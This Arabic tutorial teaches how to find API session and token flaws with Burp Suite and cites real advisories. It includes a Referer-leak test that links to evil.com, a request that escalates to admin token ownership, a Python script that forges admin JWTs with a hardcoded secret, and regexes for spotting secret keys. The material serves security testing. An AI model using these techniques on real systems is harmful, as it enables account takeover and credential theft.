> 🧭 **Obsidian Navigation**: [[README|🏠 الرئيسية]] / [[06-api-and-modern-web/README|🚀 واجهات API والويب الحديث]] / [[06-api-and-modern-web/01-rest-api/README|📁 01-rest-api]]

---

## الدليل الشامل لصيد ثغرات جلسات الـ APIs (API Session Bugs) خطوة بخطوة في Burp Suite

بعد رحلتنا مع ثغرات التسريب المتفرقة، نصل إلى ثغرات جلسات الـ APIs. هذه الثغرات تتحكم في كيفية مصادقة الـ APIs وإدارة الصلاحيات. أي خطأ هنا يعني أن أي شخص يمكنه استخدام API نيابة عنك! سأشرح كل نوع بالتفصيل مع خطوات عملية في Burp Suite.

---

### **مقدمة: لماذا ثغرات API Sessions خطيرة؟**

الـ APIs هي العمود الفقري للتطبيقات الحديثة. إذا كان هناك ثغرة في مصادقة API، يمكن للمهاجم:
- سرقة بيانات حساسة
- تنفيذ عمليات نيابة عن المستخدمين
- استنزاف حصص الاستخدام (quotas) وتكاليف باهظة
- الوصول إلى خدمات لم يكن مصرحاً له بها

---

### **1. توكن في Query Parameters**

#### ما الذي يحدث؟
هذه من أكثر الثغرات شيوعاً وأخطرها. عندما يوضع التوكن في Query Parameters (بعد علامة `?` في الرابط)، فإنه يُسجل في:
- سجلات الخادم (server logs)
- سجلات الـ proxy
- سجل المتصفح
- رأس Referer عند الانتقال لموقع آخر

#### مثال حقيقي 1: Drupal (Issue #3534952)
في Drupal، تم اكتشاف أن توكن CSRF كان يُمرر في URL أثناء logout:
```
https://new.drupal.org/user/logout?token=7Yl4PprbW-TUhdXVM2c39NySlPeWxPp...
```
الخبراء حذروا من أن هذا يعرض التوكن للتسريب في logs وتاريخ المتصفح .

#### مثال حقيقي 2: Technitium DNS Server (أخطر!)
في Technitium DNS Server، المصادقة بالكامل تعتمد على توكن في Query Parameters:
```
GET /api/settings/get?token=<API_TOKEN>&type=General HTTP/1.1
```
الـ API لا يقبل التوكن في headers نهائياً! هذا يعني:
- كل طلب API يُسجل في logs مع التوكن
- أي شخص لديه وصول للـ logs (مسؤولين، خدمات نسخ احتياطي) يمكنه سرقة التوكن
- حتى مع HTTPS، الـ URL قد يظهر في proxy logs 

#### في Burp Suite:

**الخطوة 1: اكتشاف إذا كان التوكن في URL**
1. سجل دخولك وتصفح التطبيق
2. في Proxy → HTTP history، افحص كل الطلبات
3. ابحث عن باراميترات مثل:
   - `token=`
   - `api_key=`
   - `session=`
   - `access_token=`
   - `auth=`
   - `apikey=`

```http
GET /api/users?token=eyJhbGciOiJIUzI1NiIs... HTTP/1.1  // كارثة!
GET /api/data?api_key=sk_live_1234567890abcdef HTTP/1.1  // كارثة!
```

**الخطوة 2: اختبار تسريب التوكن عبر Referer**
1. أنشئ صفحة HTML بسيطة على خادمك (أو استخدم Burp Collaborator):
```html
<html>
<body>
  <a href="https://evil.com/collect">Click me</a>
</body>
</html>
```

2. في المتصفح وأنت مسجل دخولك، افتح الصفحة واضغط الرابط

3. افحص logs خادمك. إذا رأيت:
```http
Referer: https://target.com/api/data?token=abc123
```
هذا يعني أن التوكن سُرب عبر Referer!

**الخطوة 3: استخدام Burp Collaborator للاختبار الدقيق**
1. في Burp، اذهب إلى Burp Collaborator client
2. انسخ الرابط المولد
3. أنشئ صفحة HTML برابط لـ Collaborator
4. افتحها وأنت مسجل دخولك
5. في Collaborator، ابحث عن أي تفاعل يحوي `Referer` مع التوكن


### **2. توكن في Headers غير موثقة (X-API-Key)**

#### ما الذي يحدث؟
استخدام `X-API-Key` في headers ليس خطأ بحد ذاته، لكن المشكلة عندما يكون هذا هو الأسلوب الوحيد والـ API يثق به بدون تحقق إضافي.

#### مثال آمن (للمقارنة):
في Xoxoday، يستخدمون `x-API-key` بشكل آمن:
- المفتاح يُنشأ ويُشارك بشكل آمن
- الخادم يتحقق منه قبل معالجة أي طلب
- حتى لو عُرفت الـ URL، لا يمكن إرسال طلبات بدون المفتاح الصحيح 

#### كيف تختبر:
1. اعترض طلباً يحتوي على `X-API-Key`
2. جرب تغيير قيمة المفتاح إلى قيمة عشوائية
3. إذا قبل الطلب، هذه ثغرة!

```http
GET /api/webhook HTTP/1.1
X-API-Key: a1p2z5b7v68b9112234  // قيمة صحيحة

// اختبر:
GET /api/webhook HTTP/1.1
X-API-Key: wrongkey123  // هل يعطي 200 OK؟
```

**النتيجة الصحيحة:** يجب أن يعيد `401 Unauthorized` أو `403 Forbidden`.


### **3. توكن يمكن تمريره في أكثر من مكان**

#### ما الذي يحدث؟
التطبيق يقبل التوكن في أماكن متعددة (URL، headers، cookies). هذا يزيد من سطح الهجوم ويجعل من الصعب تتبع الثغرات.

#### كيف تختبر في Burp:

1. سجل دخولك واحصل على التوكن الصحيح

2. **اختبر كل الأماكن الممكنة:**

**في الرابط:**
```http
GET /api/data?token=abc123 HTTP/1.1
```

**في Authorization header:**
```http
GET /api/data HTTP/1.1
Authorization: Bearer abc123
```

**في Cookie:**
```http
GET /api/data HTTP/1.1
Cookie: session=abc123
```

**في Header مخصص:**
```http
GET /api/data HTTP/1.1
X-API-Token: abc123
X-API-Key: abc123
X-Session-ID: abc123
```

3. إذا قبل التطبيق التوكن في أكثر من مكان، هذه ثغرة (تزيد من احتمالية التسريب)


### **4. توكن صالح لعدة مستخدمين**

#### ما الذي يحدث؟
هذه من أخطر الثغرات. توكن واحد (مثل JWT) يمكن استخدامه للوصول إلى حسابات متعددة.

#### مثال حقيقي: CVE-2024-37905 في authentik
في authentik، أي مستخدم مصادق يمكنه إنشاء API token وتغيير `user_id` المرتبط به إلى أي مستخدم آخر (حتى مسؤول):
```python
# المهاجم يرسل طلب إنشاء توكن مع user_id = 1 (admin)
POST /api/v3/core/tokens
{
  "user": 1,  // معرف المسؤول
  "expires": "2099-12-31"
}
```
التوكن الناتج يمنح صلاحيات المسؤول للمهاجم .

#### في Burp Suite:

**الخطوة 1: اعترض طلب إنشاء توكن**
```http
POST /api/tokens HTTP/1.1
Authorization: Bearer <token_attacker>

{
  "name": "my_token",
  "expires": "2026-12-31"
}
```

**الخطوة 2: أضف حقل `user_id` أو `user`**
```json
{
  "name": "my_token",
  "expires": "2026-12-31",
  "user_id": 1,  // معرف المسؤول
  "user": 1,
  "owner": "admin"
}
```

**الخطوة 3: استخدم التوكن الجديد**
1. انسخ التوكن من الاستجابة
2. استخدمه في طلب إلى نقطة تتطلب صلاحيات مسؤول (مثل `/admin/users`)
3. إذا نجح، هذه ثغرة


### **5. توكن صالح لعدة خدمات**

#### ما الذي يحدث؟
نفس التوكن يمكن استخدامه للوصول إلى خدمات مختلفة (مثل نفس التوكن يعمل لـ API الرئيسي و API تابع).

#### كيف تختبر:
1. احصل على توكن صالح من الخدمة الرئيسية (مثل `api.target.com`)
2. استخدم نفس التوكن في خدمة فرعية (مثل `admin.target.com` أو `internal.target.com`)
3. إذا نجح، هذه ثغرة

#### مثال حقيقي (Bambuddy):
في Bambuddy، مفتاح JWT السري كان `bambuddy-secret-key-change-in-production` hardcoded في الكود. هذا المفتاح الواحد يوقع كل التوكنات لجميع الخدمات .


### **6. توكن صالح لـ endpoints أكثر من المسموح**

#### ما الذي يحدث؟
التوكن يمكنه الوصول إلى نقاط نهاية (endpoints) أكثر مما يجب. مثلاً، توكن مستخدم عادي يمكنه الوصول إلى `/admin`.

#### مثال حقيقي من Bambuddy:
الباحث اكتشف أن معظم endpoints الـ API لا تتحقق من المصادقة أصلاً! حتى بدون أي توكن، يمكن الوصول إلى:
```http
GET /api/v1/system/info  // يعمل بدون auth!
GET /api/v1/users  // يعمل بدون auth!
GET /api/v1/settings  // يعمل بدون auth!
```
هذا يعني أن أي شخص يمكنه رؤية كل بيانات النظام .

#### في Burp Suite:

**الخطوة 1: جمع كل endpoints**
استخدم أدوات مثل:
- `ffuf` مع قوائم endpoints
- `katana` للزحف
- `swagger.json` إن وجد

**الخطوة 2: اختبار endpoints بدون توكن**
1. في Repeater، أرسل طلباً إلى كل endpoint بدون أي `Authorization` header
2. إذا حصلت على `200 OK`، هذه ثغرة

```http
GET /api/admin/users HTTP/1.1
// بدون أي توكن!
```

**الخطوة 3: اختبار endpoints بتوكن مستخدم عادي**
1. سجل دخولك كمستخدم عادي واحصل على توكنه
2. استخدم هذا التوكن للوصول إلى endpoints حساسة:
```http
GET /api/admin/settings HTTP/1.1
Authorization: Bearer <token_user>
```
3. إذا نجح، هذه ثغرة تصعيد صلاحيات


### **7. توكن بدون نطاق (Scope) محدد**

#### ما الذي يحدث؟
التوكن لا يحدد الصلاحيات (scopes) التي يمنحها. أي أن التوكن الواحد يمكنه فعل كل شيء.

#### مثال حقيقي من Bambuddy:
التوكنات كانت تحتوي فقط على `sub: "admin"` و `exp: 9999999999`، بدون أي scopes. هذا يعني أن التوكن إما أن يعمل لكل شيء أو لا يعمل إطلاقاً .

#### كيف تختبر:
1. افحص التوكن في [jwt.io](https://jwt.io)
2. ابحث عن حقل `scope` أو `scp` أو `permissions`
3. إذا لم يكن موجوداً، هذه ثغرة (التوكن واسع جداً)

```json
// توكن آمن
{
  "sub": "user123",
  "scope": "read:profile write:posts",
  "exp": 1740302400
}

// توكن غير آمن
{
  "sub": "user123",
  "exp": 1740302400
}
// هذا التوكن يمكنه فعل أي شيء!
```


### **8. توكن مع نطاق واسع جداً (Scope)**

#### مثال حقيقي من GitHub Issue #637
في CLIProxyAPI، التوكن كان يحتوي على scopes:
```
https://www.googleapis.com/auth/cloud-platform
https://www.googleapis.com/auth/userinfo.email
https://www.googleapis.com/auth/userinfo.profile
```
لكن عند استخدامه مع Gemini API، فشل لأن scopes غير كافية! المشكلة كانت أن الـ API يتوقع scopess محددة لخدمة معينة .

#### مثال آخر من Atlassian (ECO-1110)
في Atlassian، API يعيد خطأ "Scope does not match" حتى مع وجود scopes صحيحة، بسبب مشكلة في التحقق .

#### كيف تختبر:
1. افحص scopes في التوكن
2. قارنها مع ما هو مطلوب لكل endpoint
3. إذا كان scope واسع جداً (مثل `*` أو `all`) هذه ثغرة
4. إذا كان scope غير موجود أصلاً، هذه ثغرة


### **9. API Key في الكود الأمامي (Frontend)**

#### ما الذي يحدث؟
هذه من أكثر الثغرات انتشاراً. المطورون يضعون API keys في كود JavaScript الذي يعمل في المتصفح، مما يعني أن أي شخص يمكنه رؤيتها.

#### مثال حقيقي 1: Dify (CVE-2025, GHSA-phpv-94hg-fv9g)
في Dify، نقطة `/console/api/workspaces/current/model-providers` كانت تعيد API keys بنص واضح:
```json
{
  "data": [
    {
      "provider": "...",
      "custom_configuration": {
        "custom_models": [
          {
            "credentials": {
              "api_key": "<plaintext_api_key>"  // كارثة!
            }
          }
        ]
      }
    }
  ]
}
```
هذا يعني أن أي مستخدم (حتى غير مسؤول) يمكنه رؤية API keys المستخدمة في النظام .

#### مثال حقيقي 2: Dyad (Issue #979)
في Dyad، Orama API key كان موجوداً في الكود الأمامي. أي شخص يفتح Developer Tools يمكنه رؤيته واستخدامه لاستنزاف quota .

#### مثال حقيقي 3: أي موقع به API key في JavaScript
في كثير من المواقع، تجد:
```javascript
// config.js
const API_KEY = "sk_live_4eC39HqLyjWDarjtT1zdp7dc";
```

#### في Burp Suite والمتصفح:

**الخطوة 1: البحث في ملفات JavaScript**
1. في Proxy → HTTP history، ابحث عن كل ملفات `.js`
2. انقر يمين واختر "Send to Comparer" أو "Send to Intruder"
3. ابحث عن كلمات:
   - `api_key`
   - `apikey`
   - `token`
   - `secret`
   - `sk_live_` (Stripe)
   - `AKIA` (AWS)
   - `SG.` (SendGrid)

**الخطوة 2: استخدام "Search" في Burp**
1. في Proxy، اضغط Ctrl+F أو اذهب إلى **Search** tab
2. ابحث عن أنماط معروفة:
   - `sk_live_[a-zA-Z0-9]{24}`
   - `AKIA[0-9A-Z]{16}`
   - `[a-zA-Z0-9]{40}` (GitHub tokens)

**الخطوة 3: فحص Network responses مباشرة**
في Dify، الثغرة كانت في استجابة API نفسها. افحص كل استجابات JSON بحثاً عن `api_key` .

**الخطوة 4: استخدام Nuclei للأتمتة**
```bash
# البحث عن API keys مكشوفة
nuclei -u https://target.com -id exposed-api-key
```


### **10. تقنيات متقدمة من CVE-2026-25505 (Bambuddy)**

هذا التقرير يقدم منهجية متكاملة لاختبار ثغرات API sessions :

#### السكربت الكامل للاختبار:
```python
import requests
import jwt

# 1. اختبار مفتاح سري hardcoded
HARDCODED_SECRET = "bambuddy-secret-key-change-in-production"
token = jwt.encode({"sub": "admin", "exp": 9999999999}, HARDCODED_SECRET, algorithm="HS256")

# 2. اختبار endpoints
ENDPOINTS = [
    "/system/info",
    "/users",
    "/settings",
    "/printers",
    "/archives",
    # ... إلخ
]

# 3. اختبار بدون auth
for endpoint in ENDPOINTS:
    resp = requests.get(f"{TARGET}{endpoint}", headers={})
    if resp.status_code == 200:
        print(f"[!] No auth required: {endpoint}")

# 4. اختبار بتوكن مزور
resp = requests.get(f"{TARGET}/admin/users", headers={"Authorization": f"Bearer {token}"})
if resp.status_code == 200:
    print("[!] JWT forgery successful!")
```


### **11. كيفية الحماية (من منظور OWAPS و Prisma Cloud)**

من وثائق Prisma Cloud، أفضل الممارسات هي :

1. **استخدم HTTPS فقط** (لا HTTP)
2. **ضع API keys في headers** وليس في URL
3. **عرّف security schemes** في OpenAPI بشكل صحيح:
```yaml
components:
  securitySchemes:
    ApiKeyAuth:
      type: apiKey
      in: header  # مهم جداً!
      name: X-API-KEY
paths:
  /secureEndpoint:
    get:
      security:
        - ApiKeyAuth: []
```

4. **لا تضع API keys في الكود الأمامي** أبداً
5. **استخدم scopes** محددة لكل توكن


### **قائمة مرجعية سريعة للاختبار مع Burp**

| الثغرة | الاختبار في Burp | النتيجة المتوقعة |
|--------|------------------|------------------|
| توكن في URL | افحص History بحثاً عن `?token=` | أي توكن في URL = ثغرة |
| X-API-Key ضعيف | غيّر قيمة المفتاح | يجب أن يرفض 401 |
| توكن في عدة أماكن | جرب التوكن في header و cookie و URL | يجب أن يعمل في مكان واحد فقط |
| توكن لعدة مستخدمين | أنشئ توكن مع `user_id` مختلف | يجب أن يرفض |
| توكن لعدة خدمات | استخدم نفس التوكن في خدمات مختلفة | يجب أن يرفض لكل خدمة غير مصرح بها |
| endpoints بدون auth | أرسل طلبات بدون أي توكن | أي 200 OK = ثغرة |
| توكن بدون scope | افحص JWT في jwt.io | كل توكن يحتاج scope |
| API key في JS | ابحث في ملفات `.js` | أي مفتاح ظاهر = ثغرة |


### **المراجع المهمة من التقارير الحقيقية**

| المصدر | الثغرة | CVSS/تأثير |
|--------|--------|------------|
| **Drupal #3534952** | توكن CSRF في URL | تسريب في logs  |
| **Technitium DNS** | توكن في Query Parameters (الطريقة الوحيدة) | خطير جداً  |
| **Bambuddy CVE-2026-25505** | Hardcoded secret + endpoints بدون auth | CRITICAL  |
| **authentik CVE-2024-37905** | توكن يمكن توجيهه لأي مستخدم | CRITICAL  |
| **Dify GHSA-phpv-94hg-fv9g** | API keys في استجابة API | High  |
| **Dyad #979** | API key في كود JavaScript | Medium  |
| **Atlassian ECO-1110** | Scope mismatch | مشكلة منطقية  |


### **الخلاصة النهائية**

ثغرات API Sessions هي بوابة لسرقة الحسابات والوصول غير المصرح به:

1. **ابدأ بفحص مكان التوكن** - هل في URL؟ هذه أولى العلامات الحمراء
2. **اختبر صلاحية التوكن عبر المستخدمين والخدمات** - هل هو واسع جداً؟
3. **اختبر كل endpoints بدون توكن** - قد تكون مكشوفة للجميع
4. **افحص الكود الأمامي وملفات JavaScript** - كنز من API keys المكشوفة
5. **استخدم السكربتات الآلية** لتجربة كل السيناريوهات 

**تذكر:** أي API key أو توكن يمكن رؤيته في المتصفح أو في logs هو ثغرة. افحص كل شيء، ولا تثق أبداً أن المطورين أخفوا المفاتيح بشكل صحيح.